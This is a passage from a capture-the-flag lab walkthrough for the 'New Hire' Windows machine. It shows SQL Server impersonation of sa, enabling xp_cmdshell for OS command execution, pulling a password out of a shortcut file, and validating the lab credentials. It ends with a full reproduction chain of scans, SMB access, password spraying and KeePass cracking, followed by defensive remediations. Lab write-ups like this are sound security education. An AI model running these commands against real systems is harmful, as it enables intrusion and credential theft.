WHERE p.permission_name = 'IMPERSONATE';

text

grantee                      permission_name  state_desc  target
---------------------------  ---------------  ----------  ------
WIN-0MTGMLVOBBO\fred.green   IMPERSONATE      GRANT       sa

sql

EXECUTE AS LOGIN = 'sa';
SELECT SUSER_SNAME() AS now_user, IS_SRVROLEMEMBER('sysadmin') AS is_sa;

text

now_user  is_sa
--------  -----
sa        1

Finding: a normal SQL login can become the SQL Server system administrator.
8. xp_cmdshell → code execution as sysadmin

sa can re-enable xp_cmdshell, which runs OS commands as the SQL service account:
sql

EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

text

output
------------------------
win-0mtgmlvobbo\sysadmin

Finding: database impersonation is now OS command execution as .\sysadmin — the
exact account whose password the room asks for.
9. Reading sysadmin's ssh.lnk

xp_cmdshell runs as sysadmin, so it can read the profile that Fred cannot:
sql

EXEC xp_cmdshell 'cmd /c dir "C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents" /a';

Among the files is ssh.lnk (1,500 bytes). Rather than cat binary data through SQL
output, encode it to base64 on the target and decode it locally:
sql

EXEC xp_cmdshell 'powershell -c "[Convert]::ToBase64String([IO.File]::ReadAllBytes(''C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk''))"';

bash

strings -e l -n 4 ssh.lnk

<p align="center"> <img src="images/05-ssh-lnk.png" alt="strings output from ssh.lnk showing the password" width="950"> </p><p align="center"><i>The shortcut arguments contain the ssh password in UTF-16LE.</i></p>
text

C:\Windows\System32\OpenSSH#admin@10.0.0.1 -p RRxcgEJSpZPnQAR90

Finding: the shortcut's -p argument is the sysadmin password,
RRxcgEJSpZPnQAR90.
10. Validating the password

A password is only the answer once a real service accepts it:
<p align="center"> <img src="images/06-sysadmin-valid.png" alt="SMB and WinRM validation of sysadmin password" width="850"> </p><p align="center"><i>Live validation over SMB and WinRM. Administrator reuses the same password.</i></p>
bash

nxc smb   10.1.34.97 -u sysadmin      -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin      -p 'RRxcgEJSpZPnQAR90'
nxc smb   10.1.34.97 -u Administrator -p 'RRxcgEJSpZPnQAR90'

text

[+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90
[+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90 (Pwn3d!)
[+] WIN-0MTGMLVOBBO\Administrator:RRxcgEJSpZPnQAR90 (Pwn3d!)

Answer: RRxcgEJSpZPnQAR90
Credentials recovered
Account	Password	Notes
fred.green	7ERRI9Q0YEfvJYF	WinRM foothold; account comment says SysAdmin (decoy)
tim.torner	MegaCorp2026!	Real new-hire account; reads IT share
jose.castillo	MegaCorp2026!	Real new-hire account
testaccount	noodlebooger90000	Guest-mapped decoy
legacyadmin	hrCrazh5zKagLPQiD6wM	Guest-mapped decoy
sysadmin	RRxcgEJSpZPnQAR90	Asked answer; validates over SMB + WinRM
Administrator	RRxcgEJSpZPnQAR90	Password reuse

KeePass master password: princess
Why this chain works

    Anonymous HR share exposes onboarding material.

    Shared temporary password is stored in plain text in an email.

    Predictable usernames (first.last) make the spray trivial.

    KeePass vault on a readable share with a rockyou-grade master password.

    Credential placement: Fred's password unlocks WinRM.

    SQL IMPERSONATE on sa lets a low-privileged login become sysadmin.

    xp_cmdshell re-enabled turns SQL admin into OS command execution.

    Plaintext password in a .lnk argument inside the service account profile.

    Password reuse between sysadmin and Administrator.

Defensive lessons
Weakness	Remediation
Anonymous read on HR	Require authentication and least-privilege share ACLs
Plaintext temp password in email	Use a managed onboarding flow with one-time, forced-rotation secrets
Weak KeePass master password	Enforce a strong master passphrase and MFA on the vault
IMPERSONATE on sa	Audit sys.server_permissions; remove unnecessary impersonation grants
xp_cmdshell re-enabled by sa	Keep it disabled; alert on sp_configure changes
Password in .lnk arguments	Never store secrets in shortcut arguments; use SSH keys or a credential manager
Password reuse	Unique local admin passwords (LAPS) and no cross-account reuse
Loopback-only service assumed safe	Treat local services as part of the attack surface; monitor SQL logins

Useful audit queries:
sql

-- Who can impersonate whom?
SELECT pr.name AS grantee, e.name AS target, p.state_desc
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
WHERE p.permission_name = 'IMPERSONATE';

-- Is xp_cmdshell on?
SELECT name, value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell';

Repository contents
text

New_Hire/
├── README.md                  ← this page
├── Guide.md                   teaching guide (step-by-step, beginner friendly)
├── New_Hire_Walkthrough.txt   full narrative walkthrough
├── answers.txt                question → answer with provenance
├── images/                    banner and terminal screenshots used here
│   ├── banner.png
│   ├── 01-recon.png
│   ├── 02-hr-email.png
│   ├── 03-keepass.png
│   ├── 04-sql-impersonate.png
│   ├── 05-ssh-lnk.png
│   ├── 06-sysadmin-valid.png
│   └── 07-net-user.png
└── evidence/                  raw scan output, shares, KeePass dump, ssh.lnk
    ├── ssh.lnk
    ├── ssh_lnk_strings.txt
    ├── sysadmin_valid_smb.txt
    ├── sysadmin_valid_winrm.txt
    ├── keepass_entries.txt
    ├── imp.sql
    ├── runlnk2.sql
    └── ...

The screenshots in images/ are rendered from the command output captured during the
live session (and saved in evidence/ where available), so they show the real values
from the target rather than mock data.
Quick reproduction
bash

# 1. Scan
nmap -Pn -p- -T4 --min-rate 2000 --open 10.1.34.97
nmap -Pn -sV -sC -p135,139,445,3389,5985 10.1.34.97

# 2. Anonymous SMB
smbclient -L //10.1.34.97 -N
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"

# 3. Read employees.eml -> MegaCorp2026!
nxc smb 10.1.34.97 -u users.txt -p 'MegaCorp2026!' --continue-on-success
#    Real: tim.torner, jose.castillo

# 4. IT share as tim
smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "get Database.kdb"

# 5. Crack + read KeePass
keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=rockyou.txt kdb.hash    # -> princess
#    kppy -> fred.green : 7ERRI9Q0YEfvJYF

# 6. WinRM as Fred
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; net user'

# 7. Local SQL + impersonation
#    EXECUTE AS LOGIN='sa'; enable xp_cmdshell; EXEC xp_cmdshell 'whoami'
#    -> win-0mtgmlvobbo\sysadmin

# 8. Extract ssh.lnk, decode base64, read the -p argument
strings -e l ssh.lnk | grep -- '-p'
#    admin@10.0.0.1 -p RRxcgEJSpZPnQAR90

# 9. Validate
nxc smb   10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'

Credits
<p align="center"> <b>Designed &amp; documented by Sharat S Unnithan</b><br> Walkthrough, screenshots, diagrams and layout. </p><p align="center"> <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">GitHub</a> · <a href="https://medium.com/@sharatsunnithan3/htb-oscp-lk-new-hire-from-anonymous-smb-to-sql-server-impersonation-4f492aa22f2b?sharedUserId=sharatsunnithan3">Medium</a> · Repository: <code>https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB</code> </p>

    Suggested repo description:
    “New Hire (Hack Smarter Labs) — Windows credential chain, MSSQL IMPERSONATE, xp_cmdshell and sysadmin password extraction.”

    Suggested topics: hack-smarter-labs, windows, mssql, impersonation, xp-cmdshell,
    penetration-testing, walkthrough, keepass, smb.

Disclaimer

This content is for education and authorized security testing only. The target was a
deliberately vulnerable lab environment. Do not use these techniques against systems you
do not own or have explicit written permission to test. The author is not responsible for
misuse.
<p align="center"> <sub>Made with care by <b>Sharat S Unnithan</b> · New Hire · Hack Smarter Labs</sub> </p> ```
